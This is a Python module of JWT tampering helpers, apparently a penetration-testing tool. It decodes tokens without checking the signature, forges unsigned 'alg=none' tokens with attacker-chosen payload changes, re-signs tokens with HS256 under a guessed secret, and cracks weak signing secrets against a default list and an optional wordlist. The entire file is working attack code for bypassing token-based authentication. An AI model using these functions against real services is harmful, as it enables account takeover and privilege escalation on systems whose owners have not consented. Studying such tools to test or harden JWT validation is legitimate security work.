#!/usr/bin/env python3
"""
JWT analysis and tampering helpers (stdlib + optional pyjwt).

- decode without verification
- alg=none forgery
- HS256 signing / weak-secret cracking against a wordlist
"""
from __future__ import annotations

import base64
import hashlib
import hmac
import json
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple

DEFAULT_SECRETS = [
    "secret", "password", "123456", "admin", "jwt", "changeme", "key",
    "supersecret", "jwtsecret", "your-256-bit-secret", "qwerty", "letmein",
]


def _b64url_decode(part: str) -> bytes:
    pad = "=" * (-len(part) % 4)
    return base64.urlsafe_b64decode(part + pad)


def _b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def decode(token: str) -> Tuple[Dict[str, Any], Dict[str, Any]]:
    parts = token.split(".")
    if len(parts) < 2:
        raise ValueError("not a JWT")
    header = json.loads(_b64url_decode(parts[0]))
    payload = json.loads(_b64url_decode(parts[1]))
    return header, payload


def forge_none(token: str, payload_patch: Optional[Dict[str, Any]] = None) -> str:
    header, payload = decode(token)
    header = {"alg": "none", "typ": header.get("typ", "JWT")}
    if payload_patch:
        payload.update(payload_patch)
    h = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    p = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    return f"{h}.{p}."


def sign_hs256(token: str, secret: str, payload_patch: Optional[Dict[str, Any]] = None) -> str:
    header, payload = decode(token)
    header = {"alg": "HS256", "typ": header.get("typ", "JWT")}
    if payload_patch:
        payload.update(payload_patch)
    h = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    p = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    signing_input = f"{h}.{p}".encode()
    sig = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
    return f"{h}.{p}.{_b64url_encode(sig)}"


def verify_hs256(token: str, secret: str) -> bool:
    parts = token.split(".")
    if len(parts) != 3:
        return False
    signing_input = f"{parts[0]}.{parts[1]}".encode()
    expected = _b64url_encode(hmac.new(secret.encode(), signing_input, hashlib.sha256).digest())
    return hmac.compare_digest(expected, parts[2])


def crack(token: str, wordlist_path: Optional[str] = None, extra: Optional[List[str]] = None) -> Optional[str]:
    words = list(DEFAULT_SECRETS)
    if wordlist_path and Path(wordlist_path).exists():
        words += [w.strip() for w in Path(wordlist_path).read_text(errors="replace").splitlines() if w.strip()]
    if extra:
        words = extra + words
    seen = set()
    for w in words:
        if w in seen:
            continue
        seen.add(w)
        try:
            if verify_hs256(token, w):
                return w
        except Exception:
            continue
    return None
